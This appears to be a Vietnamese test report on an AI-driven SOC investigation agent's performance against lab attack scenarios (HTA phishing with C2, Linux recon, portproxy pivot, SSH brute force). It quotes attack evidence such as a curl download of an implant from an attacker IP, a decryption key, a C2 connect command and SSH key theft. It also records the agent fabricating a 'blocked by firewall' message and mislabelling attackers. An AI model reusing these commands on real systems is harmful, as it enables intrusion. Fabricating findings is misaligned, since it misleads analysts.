# 04 — Kết quả Điều tra Live Theo Từng Kịch bản (`Live Investigation Results`)

> **Hồ sơ bằng chứng:** [TC-LIVE-S1.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-LIVE-S1.json), [TC-LIVE-S2.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-LIVE-S2.json), [TC-LIVE-S3-T5.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-LIVE-S3-T5.json), [TC-TS-01.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-TS-01.json), [TC-TS-05.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-TS-05.json), [TC-TS-06.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-TS-06.json), [TC-TS-07.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-TS-07.json), [TC-NET-01.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-NET-01.json), [TC-NL-03.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-NL-03.json).

---

## 1. Kịch bản 1 (`S1`) — Phishing HTA, Downloader, C2 & Exfiltration

### 1.1. Khi neo đúng ngày tấn công chính `2026-11-13` (`TC-LIVE-S1` & `TC-NET-01`)
- **`TC-LIVE-S1`** (`ioc="10.10.50.25"`, `target_timestamp="2026-11-13T08:25:00Z"`, `time_window_minutes=60`) — **Verdict: `PASS`**:
  - Dữ liệu khớp: `68` alerts/archives nguồn (`0` `soc-replay/`) -> làm giàu lên **`838` events**, **`443` findings**, `clock_skew = 171`, `status = REQUIRES_REVIEW`, xác định đúng `attacker_ip = 10.10.50.25`, `victim_ip = 10.10.40.10`.
  - Bằng chứng thực tế trích được trong [IR_REPORT_10.10.50.25.md](file:///d:/D/TLCN/soc-agent/reports/qa_test_TC-LIVE-S1/IR_REPORT_10.10.50.25.md):
    - Đúng chuỗi `mshta.exe` chạy `C:\Users\Thanh\Desktop\SecurityPatch_KB504991.hta` (`SPL806EBeQJcZ7Z3hKco`), `cmd.exe -> curl.exe` tải `agent.exe` & `agent.enc` từ `http://10.10.50.25:8080/download/` (`0_L806EBeQJcZ7Z3wqen`), PowerShell giải mã AES `MySecretKey12345` (`IvL-06EBeQJcZ7Z3q7ER`), chạy `%TEMP%\svchost.exe -connect 10.10.50.25:11601 -ignore-cert` (`7_L_06EBeQJcZ7Z3hbTn`).
    - AI Assessment nhận diện chính xác chuỗi `Execution -> Defense Evasion -> C2`, cảnh báo không tin cậy điểm VT/AbuseIPDB = 0 vì là IP nội bộ, đồng thời nêu rõ giới hạn viễn trắc (không có bằng chứng email phishing, chưa có bằng chứng exfil thành công).
  - **Khoảng trống cắt xén do giới hạn prompt/bảng:** Kiểm tra chéo giữa `evidence_assessment.json`, các bảng Markdown của Python và phần `Diễn giải bổ sung từ LLM` trong `TC-LIVE-S1` cho thấy:
    - `update.exe` và `:4444`: có trong `evidence_assessment.json` và bảng Markdown, nhưng **biến mất trong phần phân tích LLM** (do prompt chỉ cắt tối đa 15 tiến trình / 48 findings đầu).
    - `:9999`, `netsh portproxy`, `2222`: có trong `evidence_assessment.json` nhưng **vắng mặt ở cả bảng Markdown (giới hạn 200 dòng) lẫn LLM narrative**.
- **`TC-NET-01`** (`ioc="10.10.40.10"`, cùng timestamp `08:25:00Z`) — **Verdict: `PARTIAL`**:
  - Cùng truy xuất ra **`838` events / `434` findings / `171` clock_skew**, xác định đúng `attacker_ip = 10.10.50.25`, tách bạch hợp lý Track A (HTA -> C2 `:11601`), Track B (`T1565.001` Registry `07:25Z`), Track C (`T1562.001` agent disconnected `07:43Z`).
  - **Lỗi hiển thị:** `IR_REPORT_10.10.40.10.md` liệt kê các sự kiện `utcTime=2026-10-30T19:46..20:37` trước sự kiện `2026-11-13T07:25..08:24` vì `normalize_event()` đã ghi đè `timestamp`.

### 1.2. Khi không truyền `target_timestamp` (`TC-NL-03`) hoặc test đợt `2026-10-30` (`TC-TS-07`)
- **`TC-NL-03`** (`ioc="10.10.50.25"`, không `target_timestamp`): Trôi 100% sang đợt **`soc-replay/` `2026-11-19`** (`89/89` replay alerts -> `169` events, **`1` finding**), gán nhầm Ubuntu Sensor `10.10.40.12` làm `victim_ip` và hiểu sai S1 thành quét cổng `T1046`.
- **`TC-TS-07`** (`ioc="10.10.50.25"`, `target_timestamp="2026-10-30T18:45:00Z"`): Khớp được **`1,430` bản ghi** trong wave ngày Oct 30 nhưng vì không có alert `level >= 10` (`max_alert_level <= 5`), hệ thống đóng nhầm ca S1 thật thành **`closed_noise` (T1595)** trong `2.62s` (`fast_path_summary.md` tự bịa thông điệp "đã bị Tường lửa chặn đứng"). **Verdict: `FAIL` (False Negative).**

---

## 2. Kịch bản 2 (`S2`) — Trinh sát Linux App (`10.10.20.11`) Từ Windows

### 2.1. Điều tra bằng Victim IP `10.10.20.11` không có `target_timestamp` (`TC-LIVE-S2`) — **Verdict: `FAIL`**
- Trong [TC-LIVE-S2.json](file:///d:/D/TLCN/soc-agent/docs/live-investigation-testing/test-records/TC-LIVE-S2.json): hệ thống quét `[1h, 168h]` từ `2026-11-22`, thấy 4 wave gồm cả `2026-10-28`, `2026-10-30`, `2026-11-13` (wave 3, `60` docs), và `2026-11-19` (wave 4, `217` docs), rồi tự động chọn **wave 4 mới nhất (`2026-11-19`)**.
- Kết quả: **`150/150` alerts/archives đầu vào là `soc-replay/production/...` (`2026-11-19`)**. Thực thể gán hoàn toàn sai vai trò: `attacker_ip = "10.10.20.11"`, `victim_ip = "10.10.40.12"` (Ubuntu Sensor), kỹ thuật chính ghi nhận là Zeek scan `10.10.20.11 -> 10.10.50.13` trong dữ liệu replay, bỏ lỡ toàn bộ hoạt động `windows01` (`nmap`, `curl`, `quan_tri_linux_app.txt`, `id_rsa*`) ngày `2026-11-13`.

### 2.2. Điều tra đúng khung giờ recon Windows `2026-11-13T07:48:00Z` (`TC-TS-06`) — **Verdict: `FAIL`**
- Khi neo chính xác vào lúc `windows01` chạy `nmap`/`curl` tới `10.10.20.11` (`TC-TS-06`), OpenSearch tìm thấy `20` ứng viên thực tế nhưng hậu lọc `max_allowed_delta` loại mất **`17/20` bản ghi** do `utcTime` lệch `2026-10-30`, chỉ giữ `3` sự kiện và kết thúc với **`INCONCLUSIVE` (`findings = 0`)**.
- **Lưu ý tích cực:** Ngược lại, khi xuất phát từ `10.10.40.10` (`TC-NET-01` hoặc `TC-LIVE-S1` ở `08:25Z`), `enrich_endpoint_telemetry` theo `agent.id="005"` lại lấy được chuỗi `nmap`, `curl`, `quan_tri_linux_app.txt`, `id_rsa*` và `TcpClient` tới `10.10.20.11` (nhưng nằm lẫn trong `838` event của `windows01` và bị cắt trước khi tới phần kết luận LLM).

---

## 3. Kịch bản 3 (`S3`) — Windows `portproxy` Pivot & SSH Brute Force Trên `app`

### 3.1. Điều tra nhánh SSH trên `app` (`TC-TS-01`, `TC-LIVE-S3-T5`) — **Verdict: `PARTIAL`**
- Cả hai ca chạy từ `ioc="10.10.20.1"`, `target_timestamp="2026-11-13T08:57:06Z"` (với `trigger_min_level=10` ở `TC-TS-01` và `trigger_min_level=5` ở `TC-LIVE-S3-T5`) đều cho kết quả đồng nhất ở tầng thu thập:
  - Khớp **`139` alerts/archives gốc (`0` `soc-replay/`)**, làm giàu lên **`219` events**, **`78` findings**, **`4` auth_chains**, `status = REQUIRES_REVIEW`, `attacker_ip = 10.10.20.1`, `victim_ip = 10.10.40.11`.
  - Xác định chuẩn xác tài khoản mục tiêu **`soc`**, chuỗi `6/28/10/5 failures followed by success` tại `08:57:06Z`, `09:28:28Z`, `09:29:26Z`, `09:30:12Z`, các mốc critical `09:22:21Z` (`WvM31KEBeQJcZ7Z3F7R8`).
  - Trong phần khuyến nghị, LLM đánh giá được khả năng `10.10.20.1` có thể là host nội bộ bị chiếm dùng làm bàn đạp (`TC-TS-01/IR_REPORT_10.10.20.1.md:L203`).
- **Hạn chế / Sai lệch đã quan sát ở S3:**
  1. **Không nối được sang mảnh ghép Pivot trên `windows01`:** Vì `10.10.20.1` trên `app` không chứa trực tiếp chuỗi `netsh portproxy 2222->22` hay IP `10.10.40.10`, `correlation`/`pivot` không tự động mở rộng sang `windows01` (nơi lệnh `netsh interface portproxy` nằm trong `wazuh-archives-*` ở `EPM21KEBeQJcZ7Z3f7Ag` lúc `09:21:41Z`).
  2. **Lỗi LLM quy kết nhầm nguồn rule:** Báo cáo `TC-TS-01` (`L145, L166`) ghi `"theo cảnh báo Suricata T1078"` trong khi sự kiện là Wazuh `sshd`/`syslog` rule (`100204`/`40111`).
  3. **Chạy thừa `log-collector` (Sysmon) hai lần trên máy Linux `10.10.40.11`** (`#5` và `#12` trong `ANALYST_EXECUTION_TRACE.md`), kết quả đều `"Trích xuất 0 tiến trình nghi vấn"` dù `auditd` có `/usr/lib/systemd/systemd`.

### 3.2. Zero-IOC Time-First Hunting (`TC-TS-05` trong khung S3) — **Verdict: `PARTIAL`**
- Khi gọi `ioc=null`, `target_timestamp="2026-11-13T08:57:06Z"`, `min_severity_level=5`:
  - `search_alerts_by_time_window` thu `27` alert, lấy `10.10.40.12` (Ubuntu Sensor) làm IOC mục tiêu. Sau đó `triage` báo `"No alerts found for IOC '10.10.40.12'"`, nhưng vẫn lấy `victim_ip = 10.10.40.10` (`windows01`) và thu được **`215` events / `143` findings** của giai đoạn C# SOCKS5 in-memory (`10.10.50.25:1080`) + `curl` `proxy.hta` / `pivot.hta` + `netstat -an | findstr 2222`!
  - Điểm sáng rất đáng chú ý: **LLM ở Phase 5 tự phát hiện lỗi gán nhãn của Python**, viết rõ trong báo cáo ([IR_REPORT_10.10.40.12.md:L388](file:///d:/D/TLCN/soc-agent/reports/qa_test_TC-TS-05/IR_REPORT_10.10.40.12.md#L388)): *"`10.10.40.12` được gán nhãn 'Attacker IP' nhưng không có bằng chứng trong log... Máy chủ C2/hạ tầng thực sự là `10.10.50.25`."* Tuy nhiên cấu trúc state trả về cho API vẫn giữ nguyên `attacker_ip = "10.10.40.12"`.
